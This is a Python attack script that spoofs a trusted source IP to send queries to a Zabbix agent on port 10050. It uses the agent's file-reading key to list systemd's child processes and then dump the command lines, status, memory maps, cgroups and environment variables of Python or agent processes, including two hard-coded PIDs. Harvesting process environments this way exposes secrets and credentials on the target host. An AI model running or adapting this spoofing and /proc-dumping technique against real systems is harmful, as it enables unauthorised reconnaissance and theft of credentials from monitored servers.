#!/usr/bin/env python3
import json
import os
import subprocess
import time

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))


def get(client, target_ip, key, timeout=2.0):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=1, response_timeout=timeout)
    body = (r.get("response") or {}).get("body")
    if isinstance(body, str) and len(body) > 10000:
        r["response"]["body"] = body[:10000] + f"...<truncated total={len(body)}>"
    return r


def main():
    print("=== PROC_FOCUS_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    client = RawTCPClient(IFACE, own_ip)
    try:
        # Discover host python/agent processes from systemd's direct children.
        r = get(client, target_ip, "vfs.file.contents[/proc/1/task/1/children]")
        print("SYSTEMD_CHILDREN", json.dumps(r, ensure_ascii=False))
        pids = []
        body = (r.get("response") or {}).get("body")
        if isinstance(body, str):
            pids = [int(x) for x in body.split() if x.isdigit()]

        focus = [pid for pid in pids if pid in (644, 718)]
        for pid in pids:
            cg = get(client, target_ip, f"vfs.file.contents[/proc/{pid}/cgroup]")
            cg_body = (cg.get("response") or {}).get("body", "")
            if isinstance(cg_body, str) and ("python" in cg_body.lower() or "agent" in cg_body.lower() or pid in (644, 718)):
                focus.append(pid)
            # Print cgroup for every systemd child; this is small and identifies services.
            print("PROC_CGROUP", json.dumps({"pid": pid, **cg}, ensure_ascii=False))

        for pid in sorted(set(focus)):
            for key in (
                f"vfs.file.contents[/proc/{pid}/cmdline]",
                f"vfs.file.contents[/proc/{pid}/status]",
                f"vfs.file.contents[/proc/{pid}/environ]",
                f"vfs.file.contents[/proc/{pid}/maps]",
                f"vfs.file.contents[/proc/{pid}/cgroup]",
            ):
                print("PROC_FOCUS", json.dumps({"pid": pid, **get(client, target_ip, key)}, ensure_ascii=False))
    finally:
        client.close()
    print("=== PROC_FOCUS_DONE ===")


if __name__ == "__main__":
    main()
